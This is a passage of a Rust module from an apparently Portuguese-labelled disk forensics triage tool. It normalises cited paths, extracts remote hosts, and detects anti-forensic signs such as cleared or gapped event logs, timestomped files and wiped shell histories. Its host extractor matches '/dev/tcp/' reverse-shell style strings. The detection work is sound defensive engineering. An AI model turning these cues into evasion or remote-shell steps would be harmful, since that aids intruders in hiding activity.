//! Conclusions over a disk triage, from generic rules only (nothing here names a
//! specific case, tool or file):
//! - stories: findings joined by what they are about (a file, an account, a remote
//!   host), the role each source plays and why the whole deserves attention;
//! - the state on disk of every path the artifacts cite (present, deleted and still
//!   recoverable, in the Recycle Bin, gone);
//! - anti-forensic signals: cleared or gapped event logs, deleted logs, altered file
//!   dates, mass deletions, disabled defenses, wiped shell histories;
//! - the probable incident window, where suspicious activity of different kinds
//!   concentrates.

use super::findings::Finding;
use super::fs::{recovery, Entry};
use super::triage::Vol;
use serde::{Serialize, Serializer};
use std::collections::{BTreeMap, BTreeSet, HashMap, HashSet};
use std::path::{Path, PathBuf};
use std::sync::Arc;

/// Flag the NTFS reader sets when $STANDARD_INFORMATION and $FILE_NAME dates disagree.
pub const TIMESTOMP_FLAG: &str = "Datas possivelmente alteradas";
const MAX_DELETED: usize = 500_000;
const MAX_STOMPED: usize = 20_000;
const MAX_CITED: usize = 20_000;
const MAX_STORIES: usize = 300;
const MAX_EVIDENCE: usize = 80;
/// Event logs whose numbering and clearing are checked.
const CHECKED_LOGS: [&str; 9] = [
    "security.evtx",
    "system.evtx",
    "application.evtx",
    "windows powershell.evtx",
    "microsoft-windows-powershell%4operational.evtx",
    "microsoft-windows-sysmon%4operational.evtx",
    "microsoft-windows-taskscheduler%4operational.evtx",
    "microsoft-windows-terminalservices-localsessionmanager%4operational.evtx",
    "microsoft-windows-windows defender%4operational.evtx",
];
/// Extensions of things that run (or are loaded) on Windows and Unix.
const EXEC_EXT: [&str; 26] = ["exe", "dll", "sys", "ps1", "psm1", "bat", "cmd", "vbs", "vbe", "js", "jse", "wsf", "hta", "scr", "com", "msi", "jar", "py", "pyw", "lnk", "cpl", "ocx", "sh", "pl", "so", "elf"];

fn text_id<S: Serializer>(id: &u64, s: S) -> Result<S::Ok, S::Error> {
    s.serialize_str(&id.to_string())
}

// ------------------------------------------------------------------ collection

/// A file seen during the triage walk.
#[derive(Clone, Debug, Default, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct FileRef {
    pub volume: usize,
    #[serde(serialize_with = "text_id")]
    pub id: u64,
    #[serde(serialize_with = "text_id")]
    pub parent: u64,
    pub path: String,
    pub size: u64,
    pub deleted: bool,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub recovery: Option<&'static str>,
    pub readable: bool,
    pub created: Option<String>,
    pub modified: Option<String>,
    pub changed: Option<String>,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub flags: Vec<String>,
}

impl FileRef {
    fn of(volume: usize, e: &Entry, path: &str) -> Self {
        FileRef { volume, id: e.id, parent: e.parent, path: path.to_string(), size: e.size, deleted: e.deleted, recovery: e.recovery, readable: e.readable, created: e.created.clone(), modified: e.modified.clone(), changed: e.changed.clone(), flags: e.flags.clone() }
    }
}

#[derive(Default, Debug)]
pub struct VolFacts {
    pub label: String,
    pub kind: String,
    /// Has a live `Windows\System32`.
    pub windows: bool,
    /// Has a live `/etc` or `/var/log`.
    pub unix: bool,
    pub usn: bool,
    pub prefetch: u64,
    pub evtx_live: u64,
    pub security: bool,
}

/// What the triage walk saw that the conclusions need.
#[derive(Default)]
pub struct Collector {
    pub vols: BTreeMap<usize, VolFacts>,
    pub deleted: Vec<FileRef>,
    pub stomped: Vec<FileRef>,
    /// Executable names from Prefetch file names, with the .pf itself.
    pub prefetch: Vec<(String, FileRef)>,
    /// `/var/log` files and shell histories (size checks).
    pub unix_logs: Vec<FileRef>,
    /// Live event logs the triage extracted: (path in the image, copy on disk).
    pub evtx: Vec<(String, PathBuf)>,
}

impl Collector {
    pub fn volume(&mut self, index: usize, label: &str, kind: &str) {
        let f = self.vols.entry(index).or_default();
        f.label = label.to_string();
        f.kind = kind.to_string();
    }

    pub fn see(&mut self, volume: usize, e: &Entry, path: &str) {
        let lower = path.replace('\\', "/").to_ascii_lowercase();
        let lower = lower.trim_start_matches('/');
        let facts = self.vols.entry(volume).or_default();
        if e.dir {
            if !e.deleted {
                match lower {
                    "windows/system32" => facts.windows = true,
                    "etc" | "var/log" => facts.unix = true,
                    _ => {}
                }
            }
            return;
        }
        let name = lower.rsplit('/').next().unwrap_or(lower);
        if e.deleted && self.deleted.len() < MAX_DELETED {
            self.deleted.push(FileRef::of(volume, e, path));
        }
        if e.flags.iter().any(|f| f == TIMESTOMP_FLAG) && self.stomped.len() < MAX_STOMPED {
            self.stomped.push(FileRef::of(volume, e, path));
        }
        if e.deleted {
            return;
        }
        if lower == "$extend/$usnjrnl" {
            facts.usn = true;
        }
        if (lower.starts_with("windows/prefetch/") || facts.kind == "AD1") && name.ends_with(".pf") {
            facts.prefetch += 1;
            if let Some((exe, _)) = name.rsplit_once('-') {
                if self.prefetch.len() < 50_000 {
                    self.prefetch.push((exe.to_string(), FileRef::of(volume, e, path)));
                }
            }
        }
        if lower.starts_with("windows/system32/winevt/logs/") && name.ends_with(".evtx") {
            facts.evtx_live += 1;
            if name == "security.evtx" {
                facts.security = true;
            }
        }
        // Windows XP/2003 keep .evt logs in System32\config.
        if lower.starts_with("windows/system32/config/") && name.ends_with(".evt") {
            facts.evtx_live += 1;
            if name == "secevent.evt" {
                facts.security = true;
            }
        }
        if (lower.starts_with("var/log/") || matches!(name, ".bash_history" | ".zsh_history" | ".sh_history" | ".ash_history")) && self.unix_logs.len() < 200_000 {
            self.unix_logs.push(FileRef::of(volume, e, path));
        }
    }
}

// ------------------------------------------------------------------ paths

/// A path as an artifact cited it, made comparable across artifacts.
#[derive(Clone, Debug, PartialEq)]
pub struct Cited {
    /// Drive letter (lowercase); `None` for device paths and Unix.
    pub drive: Option<char>,
    /// Path inside the volume, original case; `\` on Windows, `/` on Unix. A `*`
    /// component stands for "any user" when the artifact did not say whose.
    pub rel: String,
    pub unix: bool,
}

impl Cited {
    /// Comparison key: lowercase, `\` separators, no drive.
    pub fn key(&self) -> String {
        self.rel.to_lowercase().replace('/', "\\")
    }
    pub fn display(&self) -> String {
        if self.unix {
            format!("/{}", self.rel)
        } else {
            match self.drive {
                Some(d) => format!("{}:\\{}", d.to_ascii_uppercase(), self.rel),
                None => format!("\\{}", self.rel),
            }
        }
    }
    pub fn name(&self) -> &str {
        self.rel.rsplit(['\\', '/']).next().unwrap_or(&self.rel)
    }
    fn ext(&self) -> String {
        self.name().rsplit_once('.').map(|(_, e)| e.to_ascii_lowercase()).unwrap_or_default()
    }
    /// Part of the operating system (where interpreters and system tools live).
    pub fn system(&self) -> bool {
        let k = self.key();
        if self.unix {
            return ["bin\\", "sbin\\", "usr\\bin\\", "usr\\sbin\\", "usr\\lib\\", "usr\\libexec\\", "lib\\", "lib64\\"].iter().any(|p| k.starts_with(p));
        }
        k.starts_with("windows\\system32\\") || k.starts_with("windows\\syswow64\\") || (k.starts_with("windows\\") && !k[8..].contains('\\'))
    }
    /// Where any user can write (and where tools are usually dropped).
    pub fn user_writable(&self) -> bool {
        let k = self.key();
        if self.unix {
            return ["tmp\\", "var\\tmp\\", "dev\\shm\\"].iter().any(|p| k.starts_with(p));
        }
        (k.starts_with("users\\") && !k.starts_with("users\\default\\")) || ["programdata\\", "windows\\temp\\", "$recycle.bin\\", "perflogs\\", "temp\\", "tmp\\", "intel\\"].iter().any(|p| k.starts_with(p))
    }
    /// Where tools are dropped and run from, rather than installed: temporary
    /// folders, Downloads, the shared Public profile, the Recycle Bin, loose files at
    /// the root of ProgramData or of the drive.
    pub fn staging(&self) -> bool {
        let k = self.key();
        if self.unix {
            return self.user_writable();
        }
        let parts: Vec<&str> = k.split('\\').collect();
        let loose = |dir: &str| parts.len() == 2 && parts[0] == dir;
        parts.len() == 1
            || loose("programdata")
            || loose("users")
            || ["windows\\temp\\", "$recycle.bin\\", "perflogs\\", "temp\\", "tmp\\", "users\\public\\"].iter().any(|p| k.starts_with(p))
            || (parts.first() == Some(&"users") && parts.get(2).map(|d| matches!(*d, "downloads" | "desktop")).unwrap_or(false))
            || k.contains("\\appdata\\local\\temp\\")
            || (parts.first() == Some(&"users") && parts.get(2) == Some(&"appdata") && (parts.len() == 4 || (parts.len() == 5 && matches!(parts[3], "roaming" | "local" | "locallow"))))
    }
    pub fn executable(&self) -> bool {
        let ext = self.ext();
        (EXEC_EXT.contains(&ext.as_str()) && ext != "lnk") || (self.unix && ext.is_empty())
    }
}

const KNOWN_FOLDERS: [(&str, &str); 9] = [
    ("{6d809377-6af0-444b-8957-a3773f02200e}", "Program Files"),
    ("{7c5a40ef-a0fb-4bfc-874a-c0f2e0b9fa8e}", "Program Files (x86)"),
    ("{1ac14e77-02e7-4e5d-b744-2eb1ae5198b7}", "Windows\\System32"),
    ("{d65231b0-b2f1-4857-a4ce-a8e7c6ea7d27}", "Windows\\SysWOW64"),
    ("{f38bf404-1d43-42f2-9305-67de0b28fc23}", "Windows"),
    ("{0139d44e-6afe-49f2-8690-3dafcae6ffb8}", "ProgramData\\Microsoft\\Windows\\Start Menu\\Programs"),
    ("{a77f5d77-2e2b-44c3-a6a2-aba601054a51}", "Users\\{user}\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs"),
    ("{9e3995ab-1f9c-4f13-b827-48b24b6c7174}", "Users\\{user}\\AppData\\Roaming\\Microsoft\\Internet Explorer\\Quick Launch\\User Pinned"),
    ("{374de290-123f-4565-9164-39c4925e467b}", "Users\\{user}\\Downloads"),
];

/// Windows environment variables, as on the machine of the image (system drive C:).
fn expand(raw: &str, user: Option<&str>) -> String {
    let u = user.unwrap_or("*");
    let home = format!("C:\\Users\\{u}");
    let mut out = String::new();
    let mut rest = raw;
    while let Some(i) = rest.find('%') {
        let Some(j) = rest[i + 1..].find('%') else { break };
        let name = &rest[i + 1..i + 1 + j];
        let value = match name.to_ascii_lowercase().as_str() {
            "systemroot" | "windir" => Some("C:\\Windows".to_string()),
            "systemdrive" | "homedrive" => Some("C:".into()),
            "programfiles" | "programw6432" => Some("C:\\Program Files".into()),
            "programfiles(x86)" => Some("C:\\Program Files (x86)".into()),
            "commonprogramfiles" => Some("C:\\Program Files\\Common Files".into()),
            "programdata" | "allusersprofile" => Some("C:\\ProgramData".into()),
            "public" => Some("C:\\Users\\Public".into()),
            "userprofile" => Some(home.clone()),
            "homepath" => Some(format!("\\Users\\{u}")),
            "appdata" => Some(format!("{home}\\AppData\\Roaming")),
            "localappdata" => Some(format!("{home}\\AppData\\Local")),
            "temp" | "tmp" => Some(if user.is_some() { format!("{home}\\AppData\\Local\\Temp") } else { "C:\\Windows\\Temp".into() }),
            "comspec" => Some("C:\\Windows\\System32\\cmd.exe".into()),
            _ => None,
        };
        match value {
            Some(v) => {
                out.push_str(&rest[..i]);
                out.push_str(&v);
                rest = &rest[i + 2 + j..];
            }
            None => {
                out.push_str(&rest[..i + 1]);
                rest = &rest[i + 1..];
            }
        }
    }
    out.push_str(rest);
    out
}

fn clean(rel: &str, sep: char) -> String {
    let mut parts: Vec<&str> = Vec::new();
    for p in rel.split(['\\', '/']) {
        match p.trim_end() {
            "" | "." => {}
            ".." => {
                parts.pop();
            }
            p => parts.push(p),
        }
    }
    parts.join(&sep.to_string())
}

/// A path written by an artifact (environment variables, device paths, known
/// folders, `\SystemRoot`, Unix `~`) as a [`Cited`]; `None` for relative names.
pub fn normalize(raw: &str, user: Option<&str>) -> Option<Cited> {
    let user = user.map(str::trim).filter(|u| !u.is_empty() && !u.contains(['\\', '/']));
    let mut s = raw.trim().trim_matches(['"', '\'']).trim().to_string();
    for p in ["\\\\?\\", "\\??\\", "\\\\.\\"] {
        if let Some(r) = s.strip_prefix(p) {
            s = r.to_string();
        }
    }
    if s.contains('%') {
        s = expand(&s, user);
    }
    if let Some(r) = s.strip_prefix("~/") {
        s = match user {
            Some("root") => format!("/root/{r}"),
            Some(u) => format!("/home/{u}/{r}"),
            None => format!("/home/*/{r}"),
        };
    }
    let win = |drive: Option<char>, rel: &str| {
        let rel = clean(rel, '\\');
        (!rel.is_empty() && !rel.contains(['<', '>', '|', '?'])).then_some(Cited { drive, rel, unix: false })
    };
    let lower = s.to_ascii_lowercase();
    if lower.starts_with("\\systemroot\\") {
        return win(Some('c'), &format!("Windows\\{}", &s["\\systemroot\\".len()..]));
    }
    if let Some(after) = lower.strip_prefix("\\device\\harddiskvolume") {
        let i = after.find('\\')?;
        let at = s.len() - after.len() + i + 1;
        return win(None, &s[at..]);
    }
    if lower.starts_with('{') {
        let end = lower.find('}')?;
        let base = KNOWN_FOLDERS.iter().find(|(g, _)| *g == &lower[..=end])?.1.replace("{user}", user.unwrap_or("*"));
        return win(Some('c'), &format!("{base}\\{}", s[end + 1..].trim_start_matches('\\')));
    }
    let b = s.as_bytes();
    if b.len() >= 3 && b[0].is_ascii_alphabetic() && b[1] == b':' && (b[2] == b'\\' || b[2] == b'/') {
        return win(Some((b[0] as char).to_ascii_lowercase()), &s[3..]);
    }
    if lower.starts_with("system32\\") || lower.starts_with("syswow64\\") {
        return win(Some('c'), &format!("Windows\\{s}"));
    }
    if s.starts_with('/') && !s.starts_with("//") {
        let rel = clean(&s[1..], '/');
        return (!rel.is_empty()).then_some(Cited { drive: None, rel, unix: true });
    }
    None
}

/// Where a Windows path that starts at `start` ends, inside a command line.
fn path_end(lower: &str, start: usize) -> usize {
    let b = lower.as_bytes();
    let mut stop = b.len();
    let mut k = start + 1;
    while k < b.len() {
        let c = b[k];
        let next = |n: usize| b.get(k + n).copied().unwrap_or(0);
        if matches!(c, b'"' | b'\'' | b'|' | b'&' | b'<' | b'>' | b';' | b',' | b'\n' | b'\r' | b'\t') {
            stop = k;
            break;
        }
        if c == b' ' && (matches!(next(1), b'-' | b'/') || (next(1).is_ascii_alphabetic() && next(2) == b':' && next(3) == b'\\')) {
            stop = k;
            break;
        }
        if c == b':' && k > start + 2 && lower[k..].starts_with("://") {
            stop = lower[start..k].rfind(' ').map(|j| start + j).unwrap_or(k);
            break;
        }
        k += 1;
    }
    // The first executable extension before the stop ends the path, spaces and all.
    let mut at = start;
    while let Some(j) = lower[at..stop].find('.') {
        let dot = at + j;
        let after = &lower[dot + 1..stop];
        let len = after.find(|c: char| !c.is_ascii_alphanumeric()).unwrap_or(after.len());
        let end = dot + 1 + len;
        if EXEC_EXT.contains(&&after[..len]) && (end == stop || matches!(b[end], b' ' | b')')) {
            return end;
        }
        at = dot + 1;
    }
    lower[start..stop].find(' ').map(|j| start + j).unwrap_or(stop)
}

/// Paths inside a command line (or any text): drive paths, environment variables,
/// `\SystemRoot`, device paths, quoted paths and, for Unix sources, absolute paths.
pub fn paths_in(text: &str, unix: bool) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let lower = text.to_ascii_lowercase();
    let b = lower.as_bytes();
    let n = b.len();
    let mut i = 0;
    while i < n {
        if !b[i].is_ascii() {
            i += 1;
            continue;
        }
        let before = i == 0 || matches!(b[i - 1], b' ' | b'"' | b'\'' | b'=' | b',' | b';' | b'(' | b'\t' | b'>' | b'<' | b'|' | b'&' | b'`' | b'@');
        let starts = before
            && ((i + 2 < n && b[i].is_ascii_alphabetic() && b[i + 1] == b':' && (b[i + 2] == b'\\' || b[i + 2] == b'/'))
                || (b[i] == b'%' && lower[i + 1..].find('%').map(|j| b.get(i + 2 + j) == Some(&b'\\')).unwrap_or(false))
                || (b[i] == b'\\' && (lower[i..].starts_with("\\systemroot\\") || lower[i..].starts_with("\\??\\") || lower[i..].starts_with("\\device\\harddiskvolume"))));
        if !starts {
            i += 1;
            continue;
        }
        let quoted = i > 0 && b[i - 1] == b'"';
        let end = if quoted { lower[i..].find('"').map(|j| i + j).unwrap_or(n) } else { path_end(&lower, i) };
        let p = text[i..end].trim_end_matches([' ', ',', '.']);
        if p.len() > 3 {
            out.push(p.to_string());
        }
        i = end.max(i + 1);
    }
    if unix {
        for (i, c) in text.char_indices() {
            if c != '/' {
                continue;
            }
            let prev = text[..i].chars().last();
            if !matches!(prev, None | Some(' ' | '=' | ';' | '|' | '&' | '(' | '"' | '\'' | '`' | '>' | '<' | '\t')) {
                continue;
            }
            let end = text[i..].find(|c: char| c.is_whitespace() || matches!(c, ';' | '|' | '&' | '>' | '<' | ')' | '"' | '\'' | '`')).map(|j| i + j).unwrap_or(text.len());
            let tok = &text[i..end];
            let skip = tok.len() < 4 || !tok[1..].contains('/') || tok.starts_with("//") || (tok.starts_with("/dev/") && !tok.starts_with("/dev/shm/")) || tok.starts_with("/proc/") || tok.starts_with("/sys/") || tok.contains("://");
            if !skip {
                out.push(tok.to_string());
            }
        }
    }
    let mut seen = HashSet::new();
    out.retain(|p| seen.insert(p.to_ascii_lowercase()));
    out
}

/// Remote hosts inside a text: URL hosts, `/dev/tcp/host/port` and bare IPv4.
pub fn hosts_in(text: &str) -> Vec<String> {
    let lower = text.to_ascii_lowercase();
    let mut out: Vec<String> = Vec::new();
    for (i, _) in lower.match_indices("://") {
        if !["http", "https", "ftp", "ftps", "sftp", "ws", "wss", "smb", "tcp"].iter().any(|s| lower[..i].ends_with(s)) {
            continue;
        }
        let rest = &lower[i + 3..];
        let end = rest.find(|c: char| matches!(c, '/' | '?' | '#' | ' ' | '"' | '\'' | ')' | '\\' | ',' | ';' | '|' | '<' | '>')).unwrap_or(rest.len());
        let auth = &rest[..end];
        let host = auth.rsplit('@').next().unwrap_or(auth);
        let host = if host.starts_with('[') { host.split(']').next().unwrap_or(host).trim_start_matches('[') } else { host.split(':').next().unwrap_or(host) };
        if host.contains('.') || host.contains(':') {
            out.push(host.trim_end_matches('.').to_string());
        }
    }
    for marker in ["/dev/tcp/", "/dev/udp/"] {
        for (i, _) in lower.match_indices(marker) {
            let rest = &lower[i + marker.len()..];
            let host = rest.split(['/', ' ']).next().unwrap_or("");
            if !host.is_empty() {
                out.push(host.to_string());
            }
        }
    }
    // Bare IPv4 only when it stands alone: dotted quads glued to letters, `_` or
    // path separators are versions (`v4.0_1.0.0.0__31bf…`, `\10.0.19041.1\`).
    let b = lower.as_bytes();
    for tok in lower.split(|c: char| !(c.is_ascii_digit() || c == '.')) {
        let start = tok.as_ptr() as usize - lower.as_ptr() as usize;
        let Ok(ip) = tok.parse::<std::net::Ipv4Addr>() else { continue };
        let glued = |c: Option<&u8>| c.map(|c| c.is_ascii_alphanumeric() || matches!(c, b'_' | b'\\' | b'-' | b'.')).unwrap_or(false);
        let before = start.checked_sub(1).and_then(|i| b.get(i));
        let after = b.get(start + tok.len());
        if glued(before) || glued(after) || ip.octets()[2..] == [0, 0] {
            continue;
        }
        out.push(ip.to_string());
    }
    let mut seen = HashSet::new();
    out.retain(|h| {
        let skip = h == "localhost" || h.parse::<std::net::Ipv4Addr>().map(|ip| ip.is_loopback() || ip.is_unspecified() || ip.is_broadcast() || ip.octets()[0] == 0).unwrap_or(false);
        !skip && seen.insert(h.clone())
    });
    out
}

// ------------------------------------------------------------------ results

#[derive(Serialize, Clone, Debug)]
#[serde(rename_all = "camelCase")]
pub struct DiskState {
    /// present | deleted | recycled | missing | elsewhere
    pub state: &'static str,
    pub cited: String,
    pub volume: Option<usize>,
    pub id: Option<String>,
    pub parent: Option<String>,
    pub path: Option<String>,
    pub recovery: Option<&'static str>,
    pub readable: bool,
    pub dir: bool,
    pub size: Option<u64>,
    pub created: Option<String>,
    pub modified: Option<String>,
    pub flags: Vec<String>,
    pub note: Option<String>,
}

impl DiskState {
    fn missing(c: &Cited, state: &'static str, note: Option<String>) -> Self {
        DiskState { state, cited: c.display(), volume: None, id: None, parent: None, path: None, recovery: None, readable: false, dir: false, size: None, created: None, modified: None, flags: Vec::new(), note }
    }
    fn found(c: &Cited, state: &'static str, volume: usize, e: &Entry, path: String) -> Self {
        DiskState { state, cited: c.display(), volume: Some(volume), id: Some(e.id.to_string()), parent: Some(e.parent.to_string()), path: Some(path), recovery: e.recovery, readable: e.readable, dir: e.dir, size: (!e.dir).then_some(e.size), created: e.created.clone(), modified: e.modified.clone(), flags: e.flags.clone(), note: None }
    }
    fn recoverable(&self) -> bool {
        self.readable && !matches!(self.recovery, Some(recovery::OVERWRITTEN) | Some(recovery::NAME_ONLY))
    }
    fn stomped(&self) -> bool {
        self.flags.iter().any(|f| f == TIMESTOMP_FLAG)
    }
}

#[derive(Serialize, Clone, Debug)]
#[serde(rename_all = "camelCase")]
pub struct Evidence {
    pub time: Option<String>,
    pub role: &'static str,
    pub label: &'static str,
    pub message: String,
    pub source: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub suspicious: Option<String>,
    pub deleted: bool,
}

#[derive(Serialize, Debug)]
#[serde(rename_all = "camelCase")]
pub struct Story {
    pub key: String,
    /// file | account | host | item
    pub kind: &'static str,
    pub title: String,
    pub subject: String,
    pub aliases: Vec<String>,
    pub roles: Vec<&'static str>,
    /// Independent kinds of artifact behind the story.
    pub sources: usize,
    /// alta | média | baixa
    pub attention: &'static str,
    pub score: u32,
    pub reasons: Vec<String>,
    pub summary: String,
    pub first: Option<String>,
    pub last: Option<String>,
    pub evidence: Vec<Evidence>,
    pub disk: Option<DiskState>,
}

/// Something the page can do for a conclusion.
#[derive(Serialize, Clone, Debug)]
#[serde(rename_all = "camelCase")]
pub struct Action {
    /// recover | open | carve-logs
    pub kind: &'static str,
    pub label: String,
    pub volume: Option<usize>,
    pub id: Option<String>,
    pub parent: Option<String>,
}

#[derive(Serialize, Debug)]
#[serde(rename_all = "camelCase")]
pub struct Signal {
    pub kind: &'static str,
    /// alta | média | baixa
    pub severity: &'static str,
    pub title: String,
    pub detail: String,
    pub time: Option<String>,
    pub end: Option<String>,
    pub items: Vec<String>,
    pub actions: Vec<Action>,
}

#[derive(Serialize, Debug, Clone)]
pub struct Moment {
    pub time: String,
    pub label: String,
    pub message: String,
}

#[derive(Serialize, Debug)]
#[serde(rename_all = "camelCase")]
pub struct Window {
    pub start: String,
    pub end: String,
    pub start_ms: i64,
    pub end_ms: i64,
    pub score: u32,
    pub count: usize,
    pub reasons: Vec<(String, usize)>,
    pub moments: Vec<Moment>,
}

#[derive(Serialize, Debug)]
#[serde(rename_all = "camelCase")]
pub struct PathRow {
    pub disk: DiskState,
    /// Kinds of artifact that cite the path.
    pub by: Vec<&'static str>,
    pub suspicious: bool,
    pub story: Option<String>,
}

#[derive(Serialize, Default, Debug)]
#[serde(rename_all = "camelCase")]
pub struct PathSummary {
    pub total: usize,
    pub counts: Vec<(&'static str, usize)>,
    /// Cited paths that are not (or no longer) on the disk, most useful first.
    pub rows: Vec<PathRow>,
    pub truncated: bool,
}

#[derive(Serialize, Debug, Clone)]
pub struct Clear {
    pub time: String,
    pub channel: String,
    pub user: String,
    pub event: u32,
}

#[derive(Serialize, Debug, Clone)]
#[serde(rename_all = "camelCase")]
pub struct Gap {
    pub after: u64,
    pub before: u64,
    pub missing: u64,
    pub from: Option<String>,
    pub to: Option<String>,
}

#[derive(Serialize, Debug, Default)]
#[serde(rename_all = "camelCase")]
pub struct LogCheck {
    pub file: String,
    pub records: u64,
    pub unreadable: u64,
    pub first: Option<String>,
    pub last: Option<String>,
    pub clears: Vec<Clear>,
    pub gaps: Vec<Gap>,
    pub error: Option<String>,
}

#[derive(Serialize, Default, Debug)]
#[serde(rename_all = "camelCase")]
pub struct Insights {
    pub stories: Vec<Story>,
    pub stories_total: usize,
    pub signals: Vec<Signal>,
    pub window: Option<Window>,
    pub paths: PathSummary,
    pub logs: Vec<LogCheck>,
}

// ------------------------------------------------------------------ event logs

/// One event record, reduced to what the checks need.
#[derive(Clone, Debug, Default)]
pub struct Rec {
    pub id: u64,
    pub time: Option<String>,
    pub event: u32,
    pub provider: String,
    pub user: String,
    pub channel: String,
}

fn tag_text(xml: &str, name: &str, last: bool) -> Option<String> {
    let open = format!("<{name}");
    let at = if last { xml.rfind(&open)? } else { xml.find(&open)? };
    let rest = &xml[at + open.len()..];
    if !rest.starts_with(['>', ' ']) {
        return None;
    }
    let body = &rest[rest.find('>')? + 1..];
    let end = body.find('<')?;
    Some(body[..end].trim().to_string())
}

fn attr(xml: &str, tag: &str, name: &str) -> Option<String> {
    let at = xml.find(&format!("<{tag} "))?;
    let rest = &xml[at..xml[at..].find('>').map(|e| at + e).unwrap_or(xml.len())];
    let key = format!("{name}=\"");
    let v = &rest[rest.find(&key)? + key.len()..];
    Some(v[..v.find('"')?].to_string())
}

/// Reads an event log (at most `cap` records): (records, unreadable records).
pub fn read_evtx(path: &Path, cap: u64) -> Result<(Vec<Rec>, u64), String> {
    let mut parser = evtx::EvtxParser::from_path(path).map_err(|e| format!("EVTX: {e}"))?.with_configuration(evtx::ParserSettings::default().num_threads(1));
    let mut out = Vec::new();
    let mut bad = 0u64;
    for r in parser.records() {
        crate::operations::check()?;
        if out.len() as u64 >= cap {
            break;
        }
        match r {
            Ok(r) => {
                let xml = &r.data;
                let event = tag_text(xml, "EventID", false).and_then(|t| t.parse().ok()).unwrap_or(0);
                let clear = matches!(event, 104 | 1102);
                out.push(Rec {
                    id: r.event_record_id,
                    time: Some(r.timestamp.to_string()),
                    event,
                    provider: if clear { attr(xml, "Provider", "Name").unwrap_or_default() } else { String::new() },
                    user: if clear { tag_text(xml, "SubjectUserName", true).unwrap_or_default() } else { String::new() },
                    channel: if clear { tag_text(xml, "Channel", true).unwrap_or_default() } else { String::new() },
                });
            }
            Err(_) => bad += 1,
        }
    }
    Ok((out, bad))
}

/// Clears (1102 in Security, 104 in System) and holes in the record numbering.
pub fn check_log(file: &str, mut recs: Vec<Rec>, unreadable: u64) -> LogCheck {
    recs.sort_by_key(|r| r.id);
    recs.dedup_by_key(|r| r.id);
    let clears = recs
        .iter()
        .filter(|r| matches!(r.event, 104 | 1102) && r.provider.to_ascii_lowercase().contains("eventlog"))
        .map(|r| Clear { time: r.time.clone().unwrap_or_default(), channel: if r.event == 1102 { "Security".into() } else if r.channel.is_empty() { "?".into() } else { r.channel.clone() }, user: r.user.clone(), event: r.event })
        .collect();
    let gaps = recs
        .windows(2)
        .filter(|w| w[1].id > w[0].id + 1 && w[1].id - w[0].id - 1 <= 10_000_000)
        .map(|w| Gap { after: w[0].id, before: w[1].id, missing: w[1].id - w[0].id - 1, from: w[0].time.clone(), to: w[1].time.clone() })
        .collect();
    let times = recs.iter().filter_map(|r| r.time.as_deref());
    LogCheck { file: file.to_string(), records: recs.len() as u64, unreadable, first: times.clone().min().map(str::to_string), last: times.max().map(str::to_string), clears, gaps, error: None }
}

// ------------------------------------------------------------------ disk lookup

struct Resolver<'a> {
    vols: &'a [Vol],
    facts: &'a BTreeMap<usize, VolFacts>,
    lists: HashMap<(usize, u64), Arc<Vec<Entry>>>,
    deleted_by_name: HashMap<String, Vec<usize>>,
    deleted: &'a [FileRef],
}

impl<'a> Resolver<'a> {
    fn new(vols: &'a [Vol], c: &'a Collector) -> Self {
        let mut deleted_by_name: HashMap<String, Vec<usize>> = HashMap::new();
        for (i, d) in c.deleted.iter().enumerate() {
            let name = d.path.rsplit(['\\', '/']).next().unwrap_or(&d.path).to_lowercase();
            deleted_by_name.entry(name).or_default().push(i);
        }
        Resolver { vols, facts: &c.vols, lists: HashMap::new(), deleted_by_name, deleted: &c.deleted }
    }

    fn list(&mut self, v: usize, dir: u64) -> Arc<Vec<Entry>> {
        if let Some(l) = self.lists.get(&(v, dir)) {
            return l.clone();
        }
        let l = Arc::new(self.vols[v].fs.list(dir).unwrap_or_default());
        if self.lists.len() < 50_000 {
            self.lists.insert((v, dir), l.clone());
        }
        l
    }

    /// Follows `comps` from `dir`; a live match wins over a deleted one.
    fn walk(&mut self, v: usize, dir: u64, comps: &[String], depth: usize) -> Option<Entry> {
        let (first, rest) = comps.split_first()?;
        if depth > 64 {
            return None;
        }
        let list = self.list(v, dir);
        let mut fallback = None;
        if first == "*" {
            for d in list.iter().filter(|e| e.dir && !e.deleted && e.name != "." && e.name != "..").take(128) {
                match self.walk(v, d.id, rest, depth + 1) {
                    Some(e) if !e.deleted => return Some(e),
                    Some(e) => fallback = fallback.or(Some(e)),
                    None => {}
                }
            }
            return fallback;
        }
        let mut matches: Vec<&Entry> = list.iter().filter(|e| e.name.eq_ignore_ascii_case(first)).collect();
        matches.sort_by_key(|e| (e.deleted, e.name != *first));
        if rest.is_empty() {
            return matches.first().map(|e| (*e).clone());
        }
        for m in matches.iter().filter(|e| e.dir) {
            match self.walk(v, m.id, rest, depth + 1) {
                Some(e) if !e.deleted => return Some(e),
                Some(e) => fallback = fallback.or(Some(e)),
                None => {}
            }
        }
        fallback
    }

    fn order(&self, c: &Cited) -> Vec<usize> {
        let facts = |i: usize| self.facts.get(&self.vols[i].index);
        let all: Vec<usize> = (0..self.vols.len()).collect();
        let (first, rest): (Vec<usize>, Vec<usize>) = if c.unix {
            all.into_iter().partition(|&i| facts(i).map(|f| f.unix).unwrap_or(false))
        } else if c.drive.map(|d| d == 'c').unwrap_or(true) {
            all.into_iter().partition(|&i| facts(i).map(|f| f.windows).unwrap_or(false))
        } else {
            all.into_iter().partition(|&i| !facts(i).map(|f| f.windows).unwrap_or(false))
        };
        first.into_iter().chain(rest).collect()
    }

    /// Looks `rel` up on one volume only (by slice position).
    fn on(&mut self, v: usize, c: &Cited) -> Option<DiskState> {
        let comps: Vec<String> = c.rel.split(['\\', '/']).filter(|p| !p.is_empty()).map(str::to_string).collect();
        let root = self.vols[v].fs.root();
        let e = self.walk(v, root, &comps, 0)?;
        let path = self.vols[v].fs.path(e.id);
        Some(DiskState::found(c, if e.deleted { "deleted" } else { "present" }, self.vols[v].index, &e, path))
    }

    fn resolve(&mut self, c: &Cited) -> DiskState {
        let mut deleted: Option<DiskState> = None;
        for v in self.order(c) {
            match self.on(v, c) {
                Some(s) if s.state == "present" => return s,
                Some(s) => deleted = deleted.or(Some(s)),
                None => {}
            }
        }
        if let Some(s) = deleted {
            return s;
        }
        // A deleted file whose folder is gone too (orphans) or was renamed: same name,
